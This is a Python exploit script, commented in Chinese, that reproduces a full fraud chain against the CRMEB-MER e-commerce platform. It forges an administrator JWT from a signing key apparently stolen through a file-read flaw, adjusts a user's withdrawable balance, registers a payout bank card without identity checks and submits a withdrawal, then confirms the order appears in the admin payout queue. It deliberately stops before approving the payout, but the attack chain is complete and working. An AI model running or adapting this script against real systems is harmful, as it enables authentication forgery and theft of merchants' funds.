#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# CRMEB-MER member_spec 资金链完整复现：
#   伪造管理员 JWT -> /sys/member_spec/profile/adjust 自铸可提现余额
#   -> /sys/member_spec/promoter/create 免 KYC 建收款卡
#   -> 用户侧 /api/member_spec/settle_withdraw 提交提现单
#   -> 管理员出款队列 /sys/member_spec/points/settle_withdraw_lst 对账
#
# 用法:
#   python3 crmeb_member_spec_mint_withdraw.py https://TARGET <APP_KEY> <USER_JWT> <UID> [AMOUNT]
#   APP_KEY  : 由 /api/common/base64 任意文件读 .env 取得（见同库条目前置）
#   USER_JWT : 自控普通账号的 JWT（POST /api/auth/apple {} 或 /api/parttime/register）
#   UID      : 该 JWT 的 jti[0]，必须与 USER_JWT 对应
# 依赖: requests；必须禁用系统代理（trust_env=False），否则回包被代理污染造成假阴性。
# 说明: 本脚本不会调用 withdraw_audit/* 放款动作，只把单据停在待审核，避免造成真实资金损失。
#
# 已知硬拦（服务端原文，便于区分失败原因）：
#   extract_price < 100        -> {"status":400,"message":"最低提现金额 100 元"}
#   extract_price > 可提现余额 -> {"status":400,"message":"佣金积分可提现余额不足"}
#   bank_last4 与签约卡不符    -> {"status":400,"message":"签约银行卡后4位不正确，无法提现"}
# 费率固定 20%：100 -> fee 20 / 到账 80；300 -> fee 60 / 到账 240。

import sys, json, base64, hmac, hashlib, time, urllib.parse
import requests, urllib3
urllib3.disable_warnings()

T        = sys.argv[1].rstrip('/')
APP_KEY  = sys.argv[2].encode()
USER_JWT = sys.argv[3]
UID      = str(sys.argv[4])
AMOUNT   = sys.argv[5] if len(sys.argv) > 5 else "100.00"
HOST     = urllib.parse.urlparse(T).netloc

S = requests.Session()
S.trust_env = False   # 不吃 http_proxy/https_proxy
S.verify = False

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge_admin_jwt(key, host, jti=(1, "admin"), exp_off=31536000):
    now = int(time.time())
    head = {"typ": "JWT", "alg": "HS256"}
    body = {"iss": host, "aud": host, "iat": now, "nbf": now,
            "exp": now + exp_off, "jti": list(jti)}
    seg = (b64u(json.dumps(head, separators=(",", ":")).encode()) + b"." +
           b64u(json.dumps(body, separators=(",", ":")).encode()))
    return (seg + b"." + b64u(hmac.new(key, seg, hashlib.sha256).digest())).decode()

ADM = {"X-Token": "Bearer " + forge_admin_jwt(APP_KEY, HOST)}
USR = {"X-Token": "Bearer " + USER_JWT}

def req(method, path, headers=None, **kw):
    r = S.request(method, T + path, headers=headers or {}, timeout=20, **kw)
    try:
        return r.status_code, r.json()
    except Exception:
        return r.status_code, {"_raw": r.text[:300]}

print("== 1) 管理员会话判定：读管理员专属会员账本 ==")
st, j = req("GET", "/sys/member_spec/profile/lst?page=1&limit=500", ADM)
print("   GET /sys/member_spec/profile/lst ->", st, str(j)[:240])
if st != 200 or not (j.get("data") or {}).get("count"):
    sys.exit("[-] 管理员 JWT 不成立：检查 APP_KEY 是否为 JWT 签名密钥、iss/aud 是否等于域名")

base = None
for u in (j["data"].get("list") or []):
    if str(u.get("uid")) == UID:
        base = u; break
print("   基线 uid=%s: %s" % (UID, {k: base.get(k) for k in
      ("cumulative_points", "remaining_points", "withdrawable_balance", "phone")} if base else "未在首页命中"))

print("== 2) 先抬封顶（cumulative_points），再写可提现余额 ==")
# withdrawable_balance = min(请求值, cumulative_points - remaining_points)
st, j = req("POST", "/sys/member_spec/profile/adjust/%s" % UID, ADM,
            json={"cumulative_points": AMOUNT, "remaining_points": "0"})
print("   adjust cumulative ->", st, str(j)[:160])
st, j = req("POST", "/sys/member_spec/profile/adjust/%s" % UID, ADM,
            json={"remaining_points": "0", "withdrawable_balance": AMOUNT})
print("   adjust withdrawable ->", st, str(j)[:160])
st, j = req("GET", "/sys/member_spec/profile/lst?page=1&limit=500", ADM)
cur = next((u for u in (j.get("data") or {}).get("list", []) if str(u.get("uid")) == UID), {})
print("   回读 withdrawable_balance =", cur.get("withdrawable_balance"))
assert str(cur.get("withdrawable_balance")) not in ("", "0.00", "0"), "余额未落库，检查封顶/字段名"

print("== 3) 免 KYC 建收款卡（status 可直接置 1） ==")
st, j = req("POST", "/sys/member_spec/promoter/create", ADM, json={
    "uid": int(UID), "promote_name": "self-test", "phone": "<PHONE>",
    "id_card": "<ID_CARD_18>", "bank_card": "<BANK_CARD>",
    "bank_name": "<BANK_NAME>", "status": 1})
print("   promoter/create ->", st, str(j)[:200])
st, j = req("GET", "/sys/member_spec/promoter/lst?page=1&limit=50", ADM)
print("   promoter/lst count =", (j.get("data") or {}).get("count"), "(应能看到刚建的 uid/status=1)")

print("== 4) 用户侧确认可提现 ==")
st, j = req("GET", "/api/member_spec/settle_withdraw/preview?amount=%s" % AMOUNT, USR)
print("   preview ->", st, str(j)[:260])

print("== 5) 用户侧提交提现单 ==")
st, j = req("POST", "/api/member_spec/settle_withdraw", USR, json={
    "extract_type": "bank", "extract_price": float(AMOUNT),
    "bank_last4": "<BANK_CARD>"[-4:], "real_name": "",
    "bank_code": "", "bank_name": "", "bank_address": ""})
print("   settle_withdraw ->", st, str(j)[:260])
sn = (j.get("data") or {}).get("extract_sn")
assert sn, "未返回业务单据号，不能算提交成功"

print("== 6) 双向对账（关键判据） ==")
st, j = req("GET", "/sys/member_spec/points/settle_withdraw_lst?page=1&limit=20&status=0", ADM)
print("   管理员出款队列 ->", st, str(j)[:400])
print("   是否含 extract_sn=%s :" % sn, sn in json.dumps(j))
st, j2 = req("GET", "/api/user/extract/lst", USR)
print("   用户侧 extract/lst 是否含同单:", sn in json.dumps(j2))
st, j3 = req("GET", "/sys/member_spec/profile/lst?page=1&limit=500", ADM)
cur = next((u for u in (j3.get("data") or {}).get("list", []) if str(u.get("uid")) == UID), {})
print("   余额扣减后 withdrawable_balance =", cur.get("withdrawable_balance"))

print("""\n[完成] 已达「提现单真实提交 + 出款队列可见（status=0 待审核）」。
         不要调用 /sys/member_spec/points/withdraw_audit/<id> 等放款动作，收款卡留作对账证据即可。""")